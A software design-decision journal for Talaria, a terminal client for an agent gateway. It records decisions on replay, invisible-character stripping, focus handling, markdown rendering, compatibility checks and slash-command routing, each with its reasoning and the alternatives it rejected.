**Rejected alternative — scan for any method-shaped string literal.** A gateway event type is indistinguishable in shape from a method name: `message.delta` and `paste.collapse` are the same string to a regular expression. The scan would have been mostly false positives, and an assertion that has to be suppressed constantly stops being read.

**Rejected alternative — a hand-maintained list of methods to cross-check.** That is a second list with the same failure mode as the first, and nothing would keep the two in step.

**Revisit when.** A gateway method reaches the wire without passing through a `*_METHOD` constant or the bridge table — an inline literal at a call site, or a name assembled at runtime. The scan cannot see either, and the honest response is to change how methods are named rather than to widen the scan into guesswork.

### A replay reads one outbound frame: the operator's own submitted prompt

**Author.** post-v0.1, second operator session against a live gateway

**Decision.** `TalariaApp.ingest` still refuses to fold outbound frames through the reducer, with one exception taken only in replay mode: a recorded `prompt.submit` becomes a `user` transcript entry, via `replayed_submission_text` and `record_replayed_submission`. Live mode does not take that branch. `SUBMIT_METHOD` moves to `talaria.domain.state` and is re-exported from `talaria.ui.app`, because both ends of the method are now domain concerns.

**Why.** The gateway never echoes a submitted prompt back as an event, so the operator's line is written locally at submit time — which never happens in a replay. Replaying a recording of a real session rebuilt the agent's half of the conversation and omitted the question, making R3's own evidence method ("one live turn compared against a replay of the same frames", `talaria/cli.py`) impossible to complete and leaving R30's frame-log-driven interface visibly short a line. The text was never missing from the recording; it was in the outbound half of the frame log the whole time.

**Why live mode must not do it.** `submit_live` has already written the line before the recorder stores the frame, so an unconditional fold prints the operator's message twice — and a duplicated line reads as a message that was actually sent twice, which is worse than an absent one. `tests/replay/test_operator_line.py` fails in one direction if the branch is removed and in the other if the mode test is.

**It claims nothing about delivery.** `record_submission` takes a `DeliveryState` so the transcript can state what a live caller *observed* about the outcome. A replay observed nothing — the acknowledgement, if it came, is a later frame — so `record_replayed_submission` writes the words and stops rather than putting `confirmed` in a transcript on no evidence.

**Known gap, recorded rather than papered over.** The delivery *notes* a live run writes (`not sent`, `delivery unconfirmed`) are locally authored and cross no wire, so a replay cannot reconstruct them either. A recording of a session whose submit went unacknowledged replays as though it were fine.

**Rejected alternative — correlate the request id to its response and set the delivery state.** More faithful. Rejected for now because frames arrive in order, so the outcome is not known at the moment the request is ingested; it would need a deferred amendment to an entry already written, which the append-only transcript has no mechanism for.

**Revisit when.** A second outbound method turns out to carry state that exists nowhere else — that would make this a general "requests the replay must read" rule rather than a single exception, and it should be named as one rather than accumulating branches in `ingest`.

### The invisible-character table holds characters that leave the picture unchanged, which lets the emoji presentation selectors out

**Author.** post-v0.1, second operator session against a live gateway

**Decision.** U+FE0E and U+FE0F — VARIATION SELECTOR-15 and -16, the text and emoji presentation selectors — are removed from `defang`'s table and named in `talaria/ui/literal.PRESENTATION_SELECTORS`. Everything else stays, including U+200D ZERO WIDTH JOINER, VARIATION SELECTOR-1 through -14, and VARIATION SELECTOR-17 through -256. `defang` remains one function applied to every string; this narrows the single rule rather than splitting it.

**Why, and what the rule actually is.** The table's purpose is that the rendered path is the executed path: an operator approves a *picture*, so no two byte strings may produce one picture. Read that way the criterion is not "draws nothing" but "draws nothing **and changes nothing visible**" — which is what makes a zero-width joiner dangerous, since `rm` and `r<ZWJ>m` are one picture and two commands. A presentation selector fails that criterion and is measurably not in the class: `⚠` is one cell and `⚠️` is two, so the extra bytes are on screen. `tests/ui/test_prompts.py::test_a_presentation_selector_changes_the_picture_and_a_joiner_does_not` measures it rather than asserting it, and fails if a Rich or terminal change ever makes the two render alike.

**What it does not fix, deliberately.** Emoji assembled from ZWJ sequences — a multi-person family — still arrive as their component parts with a marker between them. The joiner is the hazard; that it is also emoji syntax does not make it less of one.

**Rejected alternative — a strict `defang` for commands and a lenient one for prose.** The original module docstring rejected this and it is still rejected: two rules means one of them is eventually applied to the wrong string, and the string it would be applied to wrongly is the command.

**Rejected alternative — exempt the whole U+FE00–U+FE0F block.** Simpler as a range edit. Rejected because VS-1 through VS-14 select CJK and mathematical glyph variants a reader cannot reliably tell apart, so they fail the same picture-changes test the presentation selectors pass.

**Rejected alternative — exempt U+200D as well, so emoji work completely.** Rejected on the criterion above. It is also the case Rich itself measures wrong: `cell_len("r<ZWJ>m")` returns 1 where a terminal draws 2, so exempting it would put `wrap_command`'s column arithmetic out of step with the screen — the second way to show a command that is not the one that runs.

**Revisit when.** A terminal stack renders `⚠` and `⚠️` at the same width, which would put the presentation selectors back in the class this exempts them from — the measuring test is where that shows up. Or a reason appears to treat emoji-sequence joiners differently from bare ones, which would need a grapheme-cluster pass this deliberately does not have.

### `thinking.delta` is the activity line; `reasoning.delta` is the transcript

**Author.** post-v0.1, second operator session against a live gateway

**Decision.** `thinking.delta` writes `SessionState.thinking_notice` — one string, replaced not appended, cleared at every turn boundary, clipped to one row — which `prompt_view` projects and `activity_line` shows in place of `working…`. It never reaches the transcript and never opens a turn. `reasoning.delta` and `reasoning.available` are untouched and still carry the reasoning block in full.

**Why.** The two events are not two names for one thing. `thinking.delta` is Hermes's live spinner text, written by `run_agent._emit_wait_notice` so a stalled provider can say what it is waiting on, and Hermes documents it as rendering "as the live spinner/status line" (`run_agent.py:1047`). The model's reasoning arrives on `reasoning.delta` instead. Appending a status line to an append-only transcript is the same mistake `_ignore` already avoids for `tool.progress`, and it produced both a glued line (`· (◐) indexing...The user wants…`) and, through `reasoning.available`'s already-have-deltas guard, the wholesale loss of reasoning blocks.

**R6 is not weakened.** Its obligation is that reasoning-block content is never dropped, and the reasoning block is on the channel this leaves alone. The note is not dropped either — it moves to the region that matches what it is: one row, overwritten, describing right now.

**Rejected alternative — ignore `thinking.delta` outright**, as `tool.progress` and `tool.generating` are ignored. Cheapest, and defensible on the same argument. Rejected because the event exists precisely to answer "why has nothing happened for two minutes", and a client that shows `working…` through a ten-minute provider stall is throwing away the one signal that explains it.

**Rejected alternative — commit it to the transcript on its own line** rather than gluing it. Fixes the reported line and keeps every byte. Rejected because it is the same spam one row down: the gateway sends a frame per animation step, so a long turn writes a column of spinner frames through the middle of the conversation.

**Rejected alternative — let the note outrank the withdrawn-approval line.** Rejected: the withdrawal line is not information but a correction, on the one case where `working…` may be false. A true note about the gateway indexing does nothing to stop an operator believing a session Talaria can no longer unblock is progressing.

**Revisit when.** A gateway is seen sending reasoning prose on `thinking.delta` — which would mean a different agent runtime behind the same protocol, and would make this a content channel after all. `tests/domain/test_thinking_status.py` is where that evidence should land.

### When Talaria takes a control away, the caret goes back to the composer

**Author.** post-v0.1, second operator session against a live gateway

**Decision.** A region that removes a control holding the caret, or revokes that control's focusability, posts `CaretReleased` (`talaria/ui/focus.py`); `TalariaApp.on_caret_released` focuses the composer. Three sites raise it today: `PromptRegion.apply` when a card is removed, `AgentRows.apply` when rows are removed, and `AgentRow.bind_row` when a finished child makes its own row unfocusable. Focus moves the *operator* makes are never touched.

**Why.** Textual's own answer — `Screen._reset_focus` — hands the caret to the neighbouring entry in the focus chain, and the neighbour above every control Talaria mounts is the `VerticalScroll` region containing it. A scroll container is focusable so arrow keys scroll it, and it discards every printable key it is given, so the interface silently stops accepting text with nothing on screen to say why. The composer is the answer for the same reason it is focused at mount: it is the only widget whose whole job is to accept typing, and it is what the operator is reaching for in every case that raises this.

**Rejected alternative — assert the invariant in the render pass.** Simpler, and it would need no message: check at the end of each render that the caret is somewhere sensible and move it if not. Rejected because the render pass runs on the coalescing timer, so it would drag the caret back roughly twenty times a second from anywhere the operator deliberately put it — making the transcript impossible to focus and scroll. The defect is specifically *the caret moving without the operator*, so the fix belongs at those transitions and nowhere else. `tests/ui/test_focus_returns.py::test_a_deliberate_focus_move_is_left_alone` fails if this is ever reintroduced.

**Rejected alternative — make `PromptRegion` unfocusable while it holds no cards.** Fixes the two prompt paths cheaply and truthfully (an empty scroll region has nothing to scroll). Rejected because the caret then falls to `TranscriptPane`, which is also a `VerticalScroll` and swallows keys identically, and because it does nothing at all for the sub-agent row — whose caret is lost without any widget being removed.

**Rejected alternative — have the regions focus the composer themselves.** Fewer moving parts than a message. Rejected on ADR-0002's grain: a widget that reaches across the tree for a named sibling can only be mounted in a screen that has one, and these regions are otherwise self-contained.

**Revisit when.** A fourth site needs to raise this, or a control appears that should legitimately keep the caret after the operator answers it. Either is a sign the rule wants to be "hand back to whatever last had it" rather than "hand back to the composer" — which needs a focus history the app does not keep today.

### Inline markdown is rendered on agent prose; block markdown stays out of scope

**Author.** post-v0.1, second operator session against a live gateway

**Decision.** `talaria/ui/markdown.py` renders `**strong**`, `*emphasis*`, and backtick code spans on transcript lines whose entry kind is `assistant` or `reasoning`, consuming the delimiters. Everything else — headings, fenced blocks, lists, tables, links, block quotes — stays literal, and so does every other entry kind. Block-level rendering is queued as its own piece of work at the operator's request.

**This amends R6, deliberately.** R6 reads: *"Transcript content renders as readable plain text. Markdown, diff, and reasoning-block presentation are out of scope, but their content is never dropped."* The first clause is presentational and is what changes. The second is an obligation and does not: nothing here runs before the projection, so `TranscriptView` still publishes the agent's bytes verbatim, `terminal_read` still serves them (KTD10), and the recording still holds them. `tests/domain/test_projection.py::test_every_transcript_entry_survives_into_the_line_buffer` continues to enforce that half untouched.

**Why inline and not the rest.** `TranscriptPane` mounts one widget per line, and four separate mechanisms are stated in those terms: KTD14's cap counts widgets, the stable-prefix diff indexes lines, `_top` plus the condensed banner is a line position, and the scroll anchor subtracts evicted widget heights. Every inline construct is resolvable from one line in isolation, so it costs none of that. A heading or a fenced block is one renderable spanning many lines and breaks all four at once — plus it has a streaming problem inline rendering does not, since a code fence is ambiguous until its closer arrives.

**Why only two entry kinds.** `user` is the operator's own typed text, and echoing back something other than what they typed is its own small deceit. `tool` is program output — file contents, listings, diffs — where an asterisk is far more likely to be a glob or a C comment than a request for italics, and restyling it makes the screen disagree with the program that produced it. Both were confirmed on a live gateway: the operator's `**Judgment**` stayed literal on the `›` line in the same screen where the agent's reply rendered it bold.

**Rejected alternative — hand the line to `rich.markdown.Markdown` or any real parser.** Enormously more capable and roughly one line of code. Rejected on two counts. It emits block renderables, so it breaks the mount model above. And every renderer in this package builds a `Text` explicitly so that Rich's console markup is never parsed over gateway-supplied bytes; a parser that takes a `str` is exactly how that guarantee gets lost by accident later.

**Rejected alternative — support `_emphasis_` and `__strong__` as well.** It is valid CommonMark, and leaving it out means some agent prose renders half-styled. Rejected because CommonMark renders `__init__.py` as a bold `init`, and quietly rewriting a Python identifier is a worse defect than the asterisks this feature removes — on a client whose stated posture is that the rendered path is the executed path. Underscores are left alone entirely; `tests/ui/test_markdown.py::UNTOUCHED` pins it.

**Rejected alternative — strip markdown markers without styling them.** Cheapest possible fix for the visible complaint. Rejected because it deletes characters and puts nothing in their place, which is content loss on the surface the operator reads, and R6's surviving clause is precisely about not doing that.

**Rejected alternative — match emphasis before extracting code spans.** Simpler control flow. Rejected because asterisks inside a code span would then be styled and consumed: `` `f(**opts)` `` would render as `f(opts)` in bold, which is a wrong rendering of code rather than a cosmetic gap. Code spans are extracted first and emphasis is matched over a skeleton in which each span is a single placeholder — NUL, which is safe only because defanging removes NUL first, and a test pins that rather than trusting the comment.

**Revisit when.** Block-level rendering is taken up (see `QUEUED.md`, P2), or an operator reports prose that renders half-styled often enough to reopen the underscore decision. If the second happens, the fix is a narrower rule — underscores only when the run is not adjacent to a word character on the outside — not CommonMark's full flanking algorithm.

## 2026-08-03

### A background task that dies takes the client down, rather than being reported and left running

**Author.** v0.1 milestone-2, unit U10 (daily-driver closure), adversarial verification

**Decision.** `TalariaApp._supervise` attaches a done-callback to every fire-and-forget task the app starts — today the live startup sequence and the catalogue fetch. A non-cancellation exception is written into the transcript as a named local note and the app exits 70, the same code a failed frame stream uses.

**Why.** These two tasks are what make a live client usable. Without the startup sequence the compatibility check never ran and no session was ever opened, so the operator faces a connected client attached to nothing, with every control live. Neither coroutine is supposed to be able to raise — `LiveSource.call` returns an `RpcOutcome` on every exit rather than raising — so an exception here is a defect, and a defect that leaves the interface looking healthy is the worst shape it can take.

**Rejected alternative — report the failure and keep running.** Attractive for the catalogue fetch, whose absence only costs slash completions. Rejected because it makes the supervisor's behaviour depend on which task failed, and because the interface's own model of "the catalogue failed" (`CommandCatalog.available`) is set by `load_catalog` from an `RpcOutcome`; an exception means that path did not run, so the interface would render a state nothing had computed.

**Rejected alternative — let asyncio's "Task exception was never retrieved" warning serve.** That warning goes to stderr, underneath a full-screen Textual application. It is the status quo that produced this defect.

**Revisit when.** A third supervised task appears whose failure genuinely is survivable, or an operator reports Talaria exiting 70 for something they consider cosmetic. At that point the supervisor should take a per-task severity rather than growing a special case.

### `--record` belongs on the bare launcher, not only on `talaria record`

**Author.** v0.1 milestone-2, unit U10 (daily-driver closure), adversarial verification

**Decision.** `talaria --record [PATH]` records every frame of a live session to a frame log while the interface runs. `LiveSource` already accepted a recorder; the launcher now passes one.

**Why.** R3 — one live turn streamed to completion and its transcript compared against a replay of the same frames — is what this build's verdict names as the thing that would move it. That run has to be recorded *while somebody is driving the client*. `talaria record` attaches and dumps frames with no interface, so recording a session and using one were mutually exclusive, and the verdict document's own remediation step named something the shipped client could not do. This is the same defect shape as the paste threshold that was configurable only in the mode that ignored it, one level up.

**Rejected alternative — leave it to `talaria record` and tell the operator to run two clients.** Two clients means two sessions; a recording of a *different* session proves nothing about the one whose transcript is being compared.

**Rejected alternative — always record.** Every live session would write a frame log holding the whole conversation. R29 keeps corpora out of version control precisely because they carry session content; writing one unasked is the wrong default.

**Revisit when.** R2 and R3 have been run. If the recording turns out to be something every first attach wants, an opt-out is a better default than an opt-in.

### Malformed configuration disables its own feature; it never stops the client from starting

**Author.** v0.1 milestone-2, unit U10 (daily-driver closure), adversarial verification

**Decision.** A setting whose value is the wrong type falls back — `parse_command` returns `None` for a non-string `status.command`, `_build_paste_threshold` returns the documented defaults for a non-integer bound — and the client starts. A malformed *integer* still raises `ConfigError` from `config.py`, because that path names the variable and happens before any interface exists.

**Why.** `status.command = ["sh", "-c", "date"]` is the obvious operator guess for an argv array, and it used to produce a raw `AttributeError` traceback out of `shlex` and exit 1 — a whole terminal client refusing to start over an optional status line, once U10 put that call on the bare-`talaria` path.

**Rejected alternative — validate types at the config layer and raise.** Consistent, and it turns every future typo into an outage for a feature the operator may not even use. The asymmetry is deliberate: `config.py` raises for a value it cannot coerce *within* a setting's own type, and consumers fall back for a value of the wrong type entirely.

**Cost, stated plainly.** The fallback is silent. An operator whose status line stopped appearing has nothing to read. That is filed in `QUEUED.md` with the shape of the fix (startup notes carried into the transcript), and it is a real cost, not a rounding error.

**Revisit when.** The startup-notes mechanism exists — at that point the fallback should announce itself and this decision keeps its behaviour while losing its downside.


### A compatibility gap blocks the daily-driver verdict, not the launch

**Author.** v0.1 milestone-2, unit U10 (daily-driver closure)

**Decision.** The startup compatibility check names every gap it finds — in the composer notice and as one transcript line per blocking method — and then the client carries on and opens the session. AE7's "blocks ready" is enforced in `docs/analysis/2026-08-02-v0-1-daily-driver-verdict.md`, which is where the ready verdict lives.

**Why.** The alternative reading is that a client which cannot verify its gateway should refuse to start. Applied to the actual failure modes, that is worse for the operator in every case: a response that grew a key, a method renamed in a Hermes upgrade, or a probe that timed out on a busy machine would each cost the operator their session, at the moment they were trying to start work, for a condition they can neither diagnose from a refusal nor fix in the next five minutes. Naming the gap gives them the diagnosis *and* the session.

**Rejected alternative — refuse to start on any blocking verdict.** Rejected on the reasoning above. Also rejected because it makes the check's own correctness safety-critical: a false positive in drift detection would become an outage rather than a wrong sentence.

**Rejected alternative — a `--force` flag to start anyway.** A flag operators would learn to always pass carries no information and adds a second code path.

**Revisit when.** A real gateway has been attached (R2) and the check's false-positive rate against real responses is known. If drift detection proves precise, refusing on a *missing method* specifically — as opposed to a drifted shape — becomes defensible.

### `unproved` blocks the verdict; `not-probed` does not

**Author.** v0.1 milestone-2, unit U10

**Decision.** In `talaria/transport/compat_check.py`, a probe whose outcome is unknown (no reply, lost transport, not connected) grades `unproved` and blocks. A method that was deliberately never probed grades `not-probed` and does not block, but is counted in the report's first line on every run — including a clean one.

**Why.** These are different facts and collapsing them loses whichever one matters. "We asked and heard nothing" is a gap in evidence and AE7 says the verdict is blocked on any gap; a check that read silence as a pass would report a compatible gateway for a socket that answered nothing at all. "We deliberately did not ask, because asking would create a session" is R34 working as designed — but if that also blocked, thirteen of the eighteen methods would block every run forever and the flag would carry no information.

**What stops the second one becoming a quiet pass.** The report's summary line always states the unverified count: `gateway compatibility: 0 blocking, 13 unverified at runtime (evidence-only, R34), baseline 7f4d15515`. A summary reading "compatible" after probing five of eighteen would be a claim about thirteen it never touched.

**Correction, 2026-08-05.** The two paragraphs above said "twelve of the seventeen methods", quoted the summary line as `12 unverified at runtime`, and closed "probing five of seventeen would be a claim about twelve it never touched". All three counts were stale, not wrong when written. Commit `ec861fa` pinned `slash.exec` and took the evidence-only set from twelve to thirteen — counted directly as `classification="evidence-only"` in `talaria/domain/compat.py` at `ec861fa~1` (twelve) and at `ec861fa` (thirteen) — which also takes the required set from seventeen to eighteen. That sweep updated `tests/transport/test_compat_baseline.py` but not this entry. The corrected numbers are measured, not inferred: `tests/transport/test_compat_baseline.py:205` asserts `len(FORBIDDEN_AT_STARTUP) == 13`, and `:553` asserts the live summary line reads `13 unverified at runtime`. The decision itself is unchanged; only its arithmetic moved.

**Revisit when.** The evidence-only set shrinks — every method a live acceptance run exercises moves from inference to measurement, and the count in that line should fall.

### Sweep the status child's process group whatever the leader's reap state

**Author.** v0.1 milestone-2, unit U10

**Decision.** `StatusRunner._run_once`'s `finally` calls `_kill_process_group` unconditionally. The earlier guard — sweep only while `process.returncode is None` — is removed.

**Why.** The guard was written against pid recycling: once a child is reaped its pid is free, so signalling its group could in principle reach an unrelated one. That risk is real and it is *bounded* — this runs inside one tick, at most `timeout_seconds` after the leader exited, and `self._process` is cleared immediately afterwards so nothing signals a group whose tick has ended. For the pid to be recycled inside that window the machine would have to allocate its entire pid range in about two seconds. The leak the guard caused is *certain*: one surviving process per tick, for the whole life of the client, measured.

**Rejected alternative — keep the guard and sweep at teardown instead.** Tried, and it does stop the process outliving Talaria. It does not stop the accumulation while Talaria runs, which is the larger problem, and it made the teardown path the only thing standing between an operator and a growing process table.

**Rejected alternative — capture the pgid at spawn and verify group membership before signalling.** There is no portable way to ask "does this group still contain only my descendants", and a partial answer would be more confusing than the accepted bound.

**Revisit when.** A platform is added where pid recycling is fast (some containers reuse aggressively), or if `asyncio` gains a way to defer reaping.

### `--resume` with nothing to resume reports; it does not create

**Author.** v0.1 milestone-2, unit U10

**Decision.** When `session.most_recent` answers `{"session_id": null}` — its documented answer on a machine with no prior session (`tui_gateway/methods_session.py:234`) — Talaria says so in the notice and the transcript and opens nothing.

**Why.** The alternative is a silent substitution: the operator asked to return to their last conversation and is placed in a brand-new one that looks identical until they refer to something they said yesterday. The cost of the chosen behaviour is one extra command; the cost of the other is a confusing session and, potentially, work redone.

**Rejected alternative — fall back to `session.create` with a notice.** The notice is on the bar and is overwritten by the next thing that happens; the substitution is not.

**Revisit when.** Operators report the extra step as friction, at which point a `--resume-or-new` flag makes the intent explicit rather than assumed.

### The live startup sequence runs only for an app that was given a startup selection

**Author.** v0.1 milestone-2, unit U10

**Decision.** `TalariaApp.begin_live_startup` returns immediately unless `self.startup` is a `StartupSelection`. The launcher supplies one; the framework validation gate and every dispatcher-double test do not.

**Why.** The sequence's second half calls `session.create` or `session.resume`. Making it fire for any live-mode app would mean a test double, or a gate run pointed at a socket, opening a session on whatever is on the other end. Gating on the selection makes "this app owns a session" an explicit statement by the caller rather than an inference from `mode == "live"`.

**Rejected alternative — a separate `open_session: bool` flag.** Two parameters that must agree, where one already implies the other.

**Revisit when.** A second caller needs the compatibility check without the session open — at which point `verify_gateway()` is already a public method and can be called directly.

### Send an ordinary command through `slash.exec`, and keep `command.dispatch` as the fallback

**Author.** v0.1 milestone-2, unit U9 (slash commands and paste collapse), adversarial closing round

**Decision.** `TalariaApp.dispatch_command_live` calls `slash.exec` with the whole command line first. If that is refused it calls `command.dispatch` with the name and argument. Both replies feed the same generic renderer: `slash.exec` answers either `{"output": …}` — decoded as `SlashOutput` — or a `command.dispatch` payload it forwarded internally, which is decoded as the shape it is. The discriminator is whether the reply carries a string `type`.

**Why this is not a symmetry.** At `7f4d15515`, `command.dispatch`'s last line is `_err(rid, 4018, f"not a quick/plugin/bundle/skill command: {name}")` (`tui_gateway/methods_tools.py:1070`). Above it the handler serves only quick commands, plugin commands, skill bundles, skill commands, and twelve hardcoded name groups. The registry has 90 `CommandDef` rows. The catalogue builder drops a row when `cmd.name in _TUI_HIDDEN or cmd.gateway_only` (`methods_tools.py:272`), and those two sets overlap completely: `_TUI_HIDDEN` is `{sethome, set-home, commands, approve, deny}` (`tui_gateway/server.py:11504`), of which the four that are registry command names are all already `gateway_only`. So the filter removes exactly the 8 `gateway_only` rows and **a real catalogue carries 82 registry commands**, plus the three `_TUI_EXTRA` entries that survive the dedup guard. Note `cli_only` is *not* filtered — the 33 `cli_only` rows are catalogued too. Only a minority of those 82 — quick commands, plugin commands, skill bundles, skill commands, and twelve hardcoded name groups — is anything `command.dispatch` serves; the exact residual is not derivable from the registry alone, because three of those five sets are assembled at runtime from the operator's config and installed skills. A client that calls only `command.dispatch` therefore lists most of the catalogue with a blank availability marker, meaning "this dispatches", and refuses those rows on use. That is the same honesty clause the unit already applies to the client-local extras, failing on a set an order of magnitude larger. Hermes's own client has always had the right ordering (`ui-tui/src/app/createSlashHandler.ts:147-166`: `slash.exec` in the try, `command.dispatch` in the `.catch()`).

*An earlier version of this paragraph said the catalogue carries "roughly 78" by subtracting 8 `gateway_only` and "4 hidden" as though they were disjoint, and put the residual at "about 67".* Both numbers were recomputed from the pinned registry by parsing it: the hidden four are inside the eight, and the residual cannot be pinned down without a live catalogue. The qualitative claim the decision rests on — that `command.dispatch` alone would fail most of the listing — is unchanged and is carried by the 4018 line above, not by the arithmetic.

**Rejected alternatives.** *Keeping `command.dispatch` only and marking the affected rows unsupported* was the honest version of the status quo, and it is worse: Talaria cannot tell from a catalogue row which side of that line a command falls on, so it would have to mark almost everything unsupported or guess. *Calling `slash.exec` only* loses skill commands, which it refuses outright (`:1146`), and any command run without a focused session, which it needs and `command.dispatch` does not. *Probing at startup to learn which handler serves what* is 78 speculative dispatches, each a mutation.

**Revisit when.** The gateway merges the two handlers, or publishes per-command routing in the catalogue. Either makes the fallback dead code rather than a second real path, and dead code is the thing to remove.

### Follow an alias to what it points at, with a chain Talaria remembers

**Author.** v0.1 milestone-2, unit U9, adversarial closing round

**Decision.** An `alias` result's target is resolved and run, carrying the original argument, up to `ALIAS_FOLLOW_LIMIT` (3) hops and never onto a name already in the chain.

**Rationale.** An `alias` result names a target and runs nothing — the handler returns `{"type": "alias", "target": qc.get("target", "")}` straight out of the operator's quick-commands config (`methods_tools.py:600`). Hermes's client re-dispatches it (`createSlashHandler.ts:100-102`). Rendering the target and stopping turns a working quick command into a dead end that *looks* like a result, which is worse than an error: the transcript shows a line, so nothing appears to have gone wrong.

**Rejected alternatives.** *Following with no bound*, as the official handler does, treats an alias that points at itself as impossible. It is a config typo. *Refusing to follow and saying so* keeps the client simple and leaves the operator to retype what the gateway just told them.

**Revisit when.** A real quick-commands config is observed with a chain deeper than three, which would make the bound a limitation rather than a guard.

### Insert a large paste literally first, and refuse Enter while the collapse is out

**Author.** v0.1 milestone-2, unit U9, adversarial closing round

**Decision.** `ChatTextArea._on_paste` inserts the pasted text literally and unconditionally, then asks the gateway to collapse it; the placeholder replaces the body by search-and-replace when the reply lands. While any collapse is outstanding, Enter submits nothing and says why — except for the Talaria-local four, which never touch a socket.

**Rationale, including the cost.** Inserting literally first makes KTD4's behaviour the floor for every paste, including one whose collapse is about to fail and one arriving in replay where there is no gateway at all; every failure path then ends in the same place with no branch that clears the editor. **The cost is a window.** For the length of the round trip the composer holds the whole body, and paste-then-Enter is ordinary muscle memory: measured with the guard reverted in a disposable clone, a 401-line, 7919-character paste followed by Enter put the entire body into `prompt.submit` — the assertion `sent(gateway, SUBMIT_METHOD) == []` failed with a payload ending `'…pasted line 399'`. That is precisely the outcome KTD16 exists to prevent. Hermes's client cannot reach that state because it computes its placeholder locally and inserts *that* synchronously (`ui-tui/src/app/useComposerState.ts`), using `paste.collapse` only to backfill the path. The guard is what pays for the inversion.

**Rejected alternatives.** *Computing the placeholder locally, as Hermes does*, removes the window and makes Talaria's placeholder a claim about a file the gateway has not written yet — a reference the operator can submit before it exists. *Inserting nothing until the reply lands* makes every large paste look like a dropped keystroke for the length of an RPC, and loses the text entirely if the reply never comes. *Queueing the submit to run after the collapse* silently sends a message the operator has had no chance to see in its collapsed form.

**Revisit when.** `paste.collapse` is measured against a real gateway. If the round trip is reliably short the guard is nearly invisible; if it is slow, deferring the submit rather than refusing it becomes worth its complexity.

### Route a dispatch result by where its text goes, not by which shape it is

**Author.** v0.1 milestone-2, unit U9 (slash commands and paste collapse)

**Decision.** `talaria/domain/commands.py:render_dispatch` never reads `result.type`. U3's decoder already folds all six `command.dispatch` shapes into one record with three text destinations — `display_text` (the transcript), `submit_text` (the model), `prefill_text` (the composer) — and the renderer routes those three fields. The result is that `exec`, `plugin`, `alias`, `skill`, `send` and `prefill` take one code path, and a seventh shape that populated the same fields would take it too. Pinned by `tests/domain/test_commands.py::test_every_shape_with_the_same_fields_renders_the_same_way`, which builds six results differing *only* in their type and asserts the six renderings are one value.

**Rejected alternatives.** *A handler per result type* is the obvious reading of "six shapes" and is what the constraint "no gateway command gets a bespoke interface" is one step away from: six handlers become seven, then seven with a special case for the bundle. *A command registry mirroring Hermes's*, so Talaria knows what `/model` means, loses the first time Hermes changes it and loses silently. *A `skill` result falling back to `message` when `display` is absent* was rejected in U3 and stays rejected: the gateway emits `display` alongside `message` at every skill and bundle site, so the fallback is only reached when something is wrong, and what it would reach is the expanded scaffold the field exists to keep off the screen.

**A plain `send` renders its `message`, and that is deliberate.** A bundle carries `display`; an ordinary `send` has no projection at all — `/queue` returns the operator's own argument as `message` (`methods_tools.py:573`), `/learn` and `/init` return a built prompt (`:582`, `:590`) — so `message` is the only text there is. Hermes's own client renders it in that case (`shown ? send(message, true, shown) : send(message)`, `createSlashHandler.ts:110-114`) and Talaria matches it, because the only way to treat `/queue` and `/learn` differently is a branch on the command name, which is the one design this unit forbids. `COMMAND_OUTPUT_CLIP` is what keeps a built prompt from displacing the conversation it was run inside. *An earlier version of this entry claimed the opposite of what the code does*, which is the failure a durable journal is least able to afford; it was corrected after measurement, and `tests/domain/test_commands.py::test_a_send_with_no_display_renders_its_message` now pins the behaviour the entry describes.

**One conditional survives, and it is about destinations rather than shapes.** A result that carries `prefill_text` writes `(prefilled into the composer)` to the transcript instead of the body. A `/goal` prefill is routinely a couple of thousand characters; printing it in both places makes the copy the operator cannot edit the larger of the two.

**Revisit when.** The gateway grows a result shape that needs a fourth destination — a file to open, a panel to show — rather than a fourth field in one of the existing three. That is the point at which "route the destinations" stops being complete, and it is a bigger change than adding a branch.

### Identify the gateway's client-local commands by name *and* category

**Author.** v0.1 milestone-2, unit U9

**Decision.** An entry is unsupported when its name is one of `/density`, `/logs`, `/mouse`, `/sessions` **and** its catalogue category is `TUI`. Both halves are required.

**This already discriminates today, on one of the four names.** The registry defines `CommandDef("sessions", "Browse and resume previous sessions", "Session")` (`hermes_cli/commands.py:180`), so the gateway's dedup guard drops the `/sessions` extra and a real `commands.catalog` serves `/sessions` under category `Session` — dispatchable. The plan's list of four client-local names is one name out of date; three render unsupported and `/sessions` renders as an ordinary command. That is a deviation from the plan text, settled by the pinned registry rather than deferred to a live run.

**Rejected alternatives.** *Name alone* refuses the dispatchable `/sessions` above. *Category alone* would refuse every future `TUI`-categorised command sight unseen, including one that is genuinely dispatchable. *Probing each of the four at startup* to see whether they error was rejected outright: `command.dispatch` is classified `evidence-only` by KTD9 precisely because dispatching is a mutation, and four speculative dispatches at startup is four side effects to learn something the catalogue already says.

**Revisit when.** Hermes moves the extras out of `_TUI_EXTRA`, gives them real handlers, or files a registry command under category `TUI` — any of which makes the pair stop discriminating. The check is one function, `_is_client_local`, and the four names and the category are named constants beside it.

### A non-positive paste-collapse bound switches that bound off

**Author.** v0.1 milestone-2, unit U9

**Decision.** `PasteThreshold.trips` treats `lines <= 0` and `byte_limit <= 0` as "this half is not in use". Setting both to zero collapses nothing; setting lines to zero leaves the byte bound working.

**Rationale.** It re-encodes the shipping client's own guard — `pasteCollapseLines > 0 && lineCount >= pasteCollapseLines` (`ui-tui/src/app/useComposerState.ts:277-280` at `7f4d15515`) — so an operator who has tuned Hermes gets the same behaviour from Talaria. It also closes the reading `QUEUED.md`'s unbounded-configuration item flagged: read as a threshold, `TALARIA_COMPOSER_PASTE_COLLAPSE_LINES=0` means "collapse at zero lines" and sends every one-word paste on a round trip.

**Rejected alternatives.** *Clamping to the KTD16 defaults* silently overrides what the operator asked for. *Raising a configuration error* stops the client from starting over a paste setting. Both were rejected because there is a reading of `0` that is useful and unambiguous, and it is the one Hermes already uses.

**Revisit when.** A third bound is added, or the setting grows a form where `0` means something else.

### The interrupt affordance belongs to the sub-agent row

**Author.** v0.1 milestone-2, unit U9

**Decision.** `subagent.interrupt` is reachable only from the row of the child it stops — a click on that row, or Enter while it is focused. Terminal rows carry no affordance at all.

**Rationale.** The call takes a `subagent_id` (`tui_gateway/methods_session.py:2806-2814`), so a global key binding would have to invent a rule for which child it meant, and the rule would be wrong exactly when it mattered: a fan-out of six with one runaway is the situation the control exists for, and "the most recent" or "the first running" is a guess about which of the six the operator was looking at. A finished child answers `found: false`, and an affordance that is always refused teaches the operator to ignore it.

**Rejected alternatives.** *A key binding plus a selection cursor* is the general answer and adds a second focus owner competing with the composer, which is the widget the whole interface is built around. *Reusing F4* was rejected on safety grounds: F4 is `session.interrupt`, whose cancelled state is sticky and suppresses every later delta, so conflating the two would let "stop this child" silently swallow the rest of the parent's reply.

